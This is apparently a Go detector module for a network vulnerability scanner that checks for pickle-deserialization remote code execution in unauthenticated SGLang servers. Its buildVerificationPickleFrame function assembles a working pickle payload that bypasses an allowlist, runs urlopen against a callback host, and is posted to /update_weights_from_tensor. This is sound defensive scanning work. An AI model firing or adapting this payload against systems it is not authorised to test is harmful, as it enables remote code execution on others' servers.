/*
 * Copyright 2026 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

// Package sglangtensorrce detects exposed unauthenticated SGLang HTTP servers
// vulnerable to unsafe pickle deserialization in /update_weights_from_tensor
// (CVE-2025-10164 and CVE-2026-86793).
package sglangtensorrce

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math"
	"net"
	"net/http"
	"net/url"
	"path"
	"strings"

	"github.com/google/goonami-scanner/common/clients/callbackserver"
	"github.com/google/goonami-scanner/core/config"
	"github.com/google/goonami-scanner/core/log"
	"github.com/google/goonami-scanner/core/module"
	goohttp "github.com/google/goonami-scanner/core/net/http"
	"github.com/google/goonami-scanner/core/net/netservice"

	dpb "github.com/google/tsunami-security-scanner/proto/go/detection_go_proto"
	npb "github.com/google/tsunami-security-scanner/proto/go/network_go_proto"
	nspb "github.com/google/tsunami-security-scanner/proto/go/network_service_go_proto"
	rpb "github.com/google/tsunami-security-scanner/proto/go/reconnaissance_go_proto"
	vpb "github.com/google/tsunami-security-scanner/proto/go/vulnerability_go_proto"
	tspb "google.golang.org/protobuf/types/known/timestamppb"
)

const (
	moduleName = "dt/sglangtensorrce"

	vulnPublisher      = "GOOGLE"
	vulnID             = "SGLANG_UPDATE_WEIGHTS_FROM_TENSOR_RCE"
	cve2025            = "CVE-2025-10164"
	cve2026            = "CVE-2026-86793"
	vulnTitle          = "Exposed Unauthenticated SGLang Deserialization RCE in /update_weights_from_tensor"
	vulnDescription    = "The target exposes an unauthenticated SGLang HTTP server whose POST /update_weights_from_tensor endpoint deserializes untrusted client-supplied tensor metadata using Python pickle (<= 0.5.3, CVE-2025-10164) or a bypassable SafeUnpickler allowlist allowing builtins.__import__ and builtins.getattr (0.5.4 through 0.5.20, CVE-2026-86793). An unauthenticated remote attacker can achieve arbitrary code execution without modifying model state."
	vulnRecommendation = "Upgrade SGLang to version 0.5.21 or later (which restricts SafeUnpickler to an exact allowlist of tensor reconstruction globals), require API authentication (--api-key and --admin-api-key), and restrict network access to SGLang HTTP ports (default 30000) using firewall rules or private VPC/RFC 1918 networking."

	maxResponseBytes   = 64 * 1024
	secretNumBytes     = 16
	maxTensorParallel  = 32
	callbackTimeoutSec = 3.0
)

var errResponseTooLarge = errors.New("HTTP response body exceeds maxResponseBytes")

type updateWeightsRequest struct {
	SerializedNamedTensors []string `json:"serialized_named_tensors"`
	LoadFormat             string   `json:"load_format"`
	FlushCache             bool     `json:"flush_cache"`
}

// Module implements module.VulnDetector for unauthenticated SGLang
// /update_weights_from_tensor deserialization vulnerabilities.
type Module struct {
	*module.BaseModule
	config      *config.Config
	secretGenFn func() (string, error)
}

func init() {
	module.RegisterDetector(moduleName, New)
}

// New constructs a new SGLang /update_weights_from_tensor RCE detector module.
func New(ctx context.Context, cfg *config.Config) (module.VulnDetector, error) {
	return &Module{
		BaseModule:  module.NewBaseModule(moduleName),
		config:      cfg,
		secretGenFn: generateSecret,
	}, nil
}

// Advisories returns the vulnerability advisory reported by this module.
func (m *Module) Advisories() []*vpb.Vulnerability {
	return []*vpb.Vulnerability{baseVulnerability()}
}

func baseVulnerability() *vpb.Vulnerability {
	return vpb.Vulnerability_builder{
		MainId: vpb.VulnerabilityId_builder{
			Publisher: vulnPublisher,
			Value:     vulnID,
		}.Build(),
		RelatedId: []*vpb.VulnerabilityId{
			vpb.VulnerabilityId_builder{Publisher: "CVE", Value: cve2026}.Build(),
			vpb.VulnerabilityId_builder{Publisher: "CVE", Value: cve2025}.Build(),
		},
		Severity:       vpb.Severity_CRITICAL,
		Title:          vulnTitle,
		Description:    vulnDescription,
		Recommendation: vulnRecommendation,
	}.Build()
}

// Detect probes HTTP services for unauthenticated SGLang servers vulnerable to
// CVE-2025-10164 or CVE-2026-86793 via POST /update_weights_from_tensor.
//
// Note: This detector intentionally does not open a weight-update session via
// POST /begin_weight_update because begin_weight_update mutates in-place
// quantized model weights and engine session state on live serving workers.
func (m *Module) Detect(ctx context.Context, service *nspb.NetworkService) (*dpb.DetectionReportList, error) {
	ctx = log.ContextForModuleAndService(ctx, m.Name(), service) // NOMUTANTS -- diagnostic logging context
	if err := ctx.Err(); err != nil {
		return nil, err
	}

	if proto := service.GetTransportProtocol(); proto != npb.TransportProtocol_TRANSPORT_PROTOCOL_UNSPECIFIED && proto != npb.TransportProtocol_TCP {
		return nil, nil
	}
	if !netservice.IsWebService(service) {
		return nil, nil
	}

	if m.config == nil || !m.config.ClientsConfig().HasCallbackServer() {
		log.InfoContextf(ctx, "Callback server is disabled; skipping SGLang /update_weights_from_tensor check.") // NOMUTANTS -- diagnostic logging
		return nil, nil
	}
	cbsClient := callbackserver.DefaultClient()
	if !cbsClient.IsCallbackServerEnabled() {
		log.InfoContextf(ctx, "Callback server is disabled; skipping SGLang /update_weights_from_tensor check.") // NOMUTANTS -- diagnostic logging
		return nil, nil
	}

	opts := goohttp.DefaultClientOptions()
	opts.DisableFollowRedirects = true
	if err := opts.LoadAuthorities(service); err != nil { // NOMUTANTS -- BuildWebRoot also validates service.GetNetworkEndpoint()
		return nil, err
	}

	webRoot, err := buildWebRootURL(service, opts)
	if err != nil {
		return nil, err
	}

	client, err := goohttp.NewClient(m.config, opts)
	if err != nil { // NOMUTANTS -- DefaultClientOptions only fails if custom TLS config is invalid
		return nil, err
	}

	modelPath, isSglang, err := m.preflightSglang(ctx, client, webRoot)
	if err != nil {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return nil, ctxErr
		}
		log.DebugContextf(ctx, log.DebugLevelService, "SGLang preflight failed on %q: %v", webRoot, err) // NOMUTANTS -- diagnostic logging
		return nil, nil
	}
	if !isSglang {
		return nil, nil
	}

	tpSize, hasTPSize, err := m.fetchTensorParallelSize(ctx, client, webRoot)
	if err != nil {
		return nil, err
	}
	if !hasTPSize {
		return nil, nil
	}

	secret, err := m.secretGenFn()
	if err != nil {
		return nil, err
	}
	callbackURI, err := cbsClient.GetHTTPCallbackURI(secret)
	if err != nil { // NOMUTANTS -- IsCallbackServerEnabled was verified above and sha3.New224 never fails
		return nil, err
	}

	endpointURL := webRoot + "/update_weights_from_tensor"
	timedOut, err := m.sendVerificationProbe(ctx, client, endpointURL, callbackURI, tpSize)
	if err != nil {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return nil, ctxErr
		}
		if !timedOut {
			log.DebugContextf(ctx, log.DebugLevelService, "SGLang verification POST failed on %q: %v", endpointURL, err) // NOMUTANTS -- diagnostic logging
			return nil, nil
		}
	}

	hasInteraction, err := cbsClient.HasInteraction(ctx, secret)
	if err != nil {
		if ctxErr := ctx.Err(); ctxErr != nil {
			return nil, ctxErr
		}
		log.DebugContextf(ctx, log.DebugLevelService, "TCS polling error for %q: %v", endpointURL, err) // NOMUTANTS -- diagnostic logging
		return nil, nil
	}
	if !hasInteraction {
		return nil, nil
	}

	return buildDetectionReport(service, endpointURL, modelPath, tpSize), nil
}

func buildWebRootURL(service *nspb.NetworkService, opts *goohttp.ClientOptions) (string, error) {
	webRoot, err := netservice.BuildWebRoot(service)
	if err != nil {
		return "", err
	}
	fallback := strings.TrimRight(webRoot, "/")
	baseURL, err := url.Parse(fallback)
	if err != nil { // NOMUTANTS -- BuildWebRoot always formats a valid http/https URL
		return "", err
	}

	appRoot := strings.TrimSpace(service.GetServiceContext().GetWebServiceContext().GetApplicationRoot())
	if appRoot == "" { // NOMUTANTS -- fast-path avoids reparsing empty ApplicationRoot
		return fallback, nil
	}

	parsedAppRoot, err := url.Parse(appRoot)
	if err != nil {
		return fallback, nil
	}
	scheme := parsedAppRoot.Scheme
	if scheme != "" && !strings.EqualFold(scheme, "http") && !strings.EqualFold(scheme, "https") {
		return fallback, nil
	}
	if parsedAppRoot.Host != "" && !opts.IsAuthorityAllowed(parsedAppRoot) {
		return fallback, nil
	}

	rawPath := parsedAppRoot.Path
	if unescaped, err := url.PathUnescape(rawPath); err == nil {
		rawPath = unescaped
	}
	if idx := strings.IndexAny(rawPath, "?#"); idx >= 0 {
		rawPath = rawPath[:idx]
	}
	cleaned := path.Clean("/" + rawPath)

	candidateURL := url.URL{
		Scheme: baseURL.Scheme,
		Host:   baseURL.Host,
		Path:   cleaned,
	}
	if goohttp.IsURLPathForbidden(&candidateURL, opts.ForbiddenPaths) {
		return fallback, nil
	}
	return strings.TrimRight(candidateURL.String(), "/"), nil
}

func (m *Module) preflightSglang(ctx context.Context, client goohttp.Client, webRoot string) (string, bool, error) {
	for _, p := range []string{"/model_info", "/get_model_info"} {
		status, body, err := doGET(ctx, client, webRoot+p)
		if err != nil {
			return "", false, err
		}
		if status == http.StatusOK {
			modelPath, ok := parseModelInfo(body)
			return modelPath, ok, nil
		}
		if status == http.StatusNotFound || status == http.StatusMethodNotAllowed {
			continue
		}
		return "", false, nil
	}
	return "", false, nil
}

func (m *Module) fetchTensorParallelSize(ctx context.Context, client goohttp.Client, webRoot string) (int, bool, error) {
	for _, p := range []string{"/server_info", "/get_server_info"} {
		status, body, err := doGET(ctx, client, webRoot+p)
		if err != nil {
			if ctxErr := ctx.Err(); ctxErr != nil {
				return 0, false, ctxErr
			}
			return 0, false, nil
		}
		if status == http.StatusNotFound || status == http.StatusMethodNotAllowed {
			continue
		}
		if status != http.StatusOK {
			return 0, false, nil
		}
		tp, ok := parseTensorParallelSize(body)
		return tp, ok, nil
	}
	return 0, false, nil
}

func parseTensorParallelSize(body []byte) (int, bool) {
	var parsed map[string]any
	if err := json.Unmarshal(body, &parsed); err != nil {
		return 0, false
	}
	rawTP, ok := parsed["tp_size"].(float64)
	if !ok {
		return 0, false
	}
	if math.IsNaN(rawTP) || math.IsInf(rawTP, 0) { // NOMUTANTS -- IEEE-754 NaN/Inf also rejected by Trunc/range checks below
		return 0, false
	}
	if math.Trunc(rawTP) != rawTP || rawTP < 1 || rawTP > maxTensorParallel {
		return 0, false
	}
	return int(rawTP), true
}

func (m *Module) sendVerificationProbe(ctx context.Context, client goohttp.Client, endpointURL, callbackURI string, tpSize int) (bool, error) {
	encodedFrame := base64.StdEncoding.EncodeToString(buildVerificationPickleFrame(callbackURI))
	tensors := make([]string, tpSize)
	for i := range tensors {
		tensors[i] = encodedFrame
	}
	payloadBytes, err := json.Marshal(updateWeightsRequest{
		SerializedNamedTensors: tensors,
		LoadFormat:             "direct",
		FlushCache:             false,
	})
	if err != nil { // NOMUTANTS -- updateWeightsRequest contains only strings and bool
		return false, err
	}

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpointURL, bytes.NewReader(payloadBytes))
	if err != nil { // NOMUTANTS -- endpointURL is built from a validated url.URL
		return false, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		var netErr net.Error
		if errors.As(err, &netErr) && netErr.Timeout() {
			return true, err
		}
		return false, err
	}
	_, _ = io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes)) // NOMUTANTS -- best-effort body drain for connection reuse
	_ = resp.Body.Close()                                          // NOMUTANTS -- resource cleanup
	return false, nil
}

func doGET(ctx context.Context, client goohttp.Client, targetURL string) (int, []byte, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil { // NOMUTANTS -- targetURL is built from a validated url.URL
		return 0, nil, err
	}
	req.Header.Set("Accept", "application/json")
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	body, readErr := io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes+1))
	_ = resp.Body.Close() // NOMUTANTS -- resource cleanup
	if readErr != nil {
		return resp.StatusCode, nil, readErr
	}
	if len(body) > maxResponseBytes {
		return resp.StatusCode, nil, errResponseTooLarge
	}
	return resp.StatusCode, body, nil
}

func parseModelInfo(body []byte) (string, bool) {
	var parsed map[string]any
	if err := json.Unmarshal(body, &parsed); err != nil {
		return "", false
	}
	modelPath, hasModel := parsed["model_path"].(string)
	tokenizerPath, hasTokenizer := parsed["tokenizer_path"].(string)
	if !hasModel || !hasTokenizer || modelPath == "" || tokenizerPath == "" {
		return "", false
	}
	return modelPath, true
}

// buildVerificationPickleFrame constructs a deterministic Protocol-2 Python
// pickle stream using only builtins.getattr and builtins.__import__ that runs
// urllib.request.urlopen(callbackURI, None, 3.0) inside a joined daemon
// threading.Thread (suppressing network/HTTP exceptions inside the thread) and
// returns an empty list [] so update_weights_from_tensor performs zero weight
// mutations.
func buildVerificationPickleFrame(callbackURI string) []byte {
	var buf bytes.Buffer
	// PROTO 2
	buf.Write([]byte{0x80, 0x02})

	// Resolve threading.Thread via getattr(__import__("threading", None, None, ("Thread",)), "Thread")
	writeGetattrImport(&buf, "threading", "Thread")

	// Call Thread(None, urlopen, None, (callbackURI, None, callbackTimeoutSec))
	buf.WriteByte('(') // MARK
	buf.WriteByte('N') // group=None
	writeGetattrImport(&buf, "urllib.request", "urlopen")
	buf.WriteByte('N') // name=None
	writeBinUnicode(&buf, callbackURI)
	buf.WriteByte('N')
	writeBinFloat(&buf, callbackTimeoutSec)
	buf.WriteByte(0x87)         // TUPLE3 -> (callbackURI, None, 3.0)
	buf.WriteString("tRq\x000") // TUPLE, REDUCE, BINPUT 0, POP

	// getattr(t, "__setattr__")("daemon", True)
	writeThreadAttr(&buf, "__setattr__")
	writeBinUnicode(&buf, "daemon")
	buf.Write([]byte{0x88, 0x86, 'R', '0'}) // NEWTRUE, TUPLE2, REDUCE, POP

	// getattr(t, "start")()
	writeThreadAttr(&buf, "start")
	buf.WriteString(")R0") // EMPTY_TUPLE, REDUCE, POP

	// getattr(t, "join")(callbackTimeoutSec)
	writeThreadAttr(&buf, "join")
	writeBinFloat(&buf, callbackTimeoutSec)
	buf.Write([]byte{0x85, 'R', '0'}) // TUPLE1, REDUCE, POP

	// Return []
	buf.WriteString("].") // EMPTY_LIST, STOP
	return buf.Bytes()
}

func writeGetattrImport(buf *bytes.Buffer, mod, attr string) {
	buf.WriteString("cbuiltins\ngetattr\n(cbuiltins\n__import__\n(")
	writeBinUnicode(buf, mod)
	buf.WriteString("NN")
	writeBinUnicode(buf, attr)
	buf.Write([]byte{0x85, 't', 'R'}) // TUPLE1, TUPLE, REDUCE
	writeBinUnicode(buf, attr)
	buf.WriteString("tR") // TUPLE, REDUCE
}

func writeThreadAttr(buf *bytes.Buffer, attr string) {
	buf.WriteString("cbuiltins\ngetattr\nh\x00") // GLOBAL builtins.getattr, BINGET 0
	writeBinUnicode(buf, attr)
	buf.Write([]byte{0x86, 'R'}) // TUPLE2, REDUCE
}

func writeBinFloat(buf *bytes.Buffer, v float64) {
	buf.WriteByte('G') // BINFLOAT IEEE-754 big-endian float64
	var floatBuf [8]byte
	binary.BigEndian.PutUint64(floatBuf[:], math.Float64bits(v))
	buf.Write(floatBuf[:])
}

func writeBinUnicode(buf *bytes.Buffer, s string) {
	buf.WriteByte('X') // BINUNICODE + 4-byte LE uint32 length
	var lenBuf [4]byte
	binary.LittleEndian.PutUint32(lenBuf[:], uint32(len(s)))
	buf.Write(lenBuf[:])
	buf.WriteString(s)
}

func generateSecret() (string, error) {
	raw := make([]byte, secretNumBytes)
	if _, err := rand.Read(raw); err != nil { // NOMUTANTS -- crypto/rand.Read fails only if OS entropy source is unavailable
		return "", err
	}
	return hex.EncodeToString(raw), nil
}

func buildDetectionReport(service *nspb.NetworkService, endpointURL, modelPath string, tpSize int) *dpb.DetectionReportList {
	evidence := fmt.Sprintf(
		"Verified unauthenticated SGLang deserialization RCE at %s (model_path=%q, tp_size=%d) via out-of-band HTTP callback.",
		endpointURL, modelPath, tpSize,
	)

	vuln := baseVulnerability()
	vuln.SetAdditionalDetails([]*vpb.AdditionalDetail{
		vpb.AdditionalDetail_builder{
			Description: "SGLang /update_weights_from_tensor out-of-band callback verification",
			TextData: vpb.TextData_builder{
				Text: evidence,
			}.Build(),
		}.Build(),
	})

	return dpb.DetectionReportList_builder{
		DetectionReports: []*dpb.DetectionReport{
			dpb.DetectionReport_builder{
				TargetInfo: rpb.TargetInfo_builder{
					NetworkEndpoints: []*npb.NetworkEndpoint{
						service.GetNetworkEndpoint(),
					},
				}.Build(),
				NetworkService:     service,
				DetectionTimestamp: tspb.Now(),
				DetectionStatus:    dpb.DetectionStatus_VULNERABILITY_VERIFIED,
				Vulnerability:      vuln,
			}.Build(),
		},
	}.Build()
}
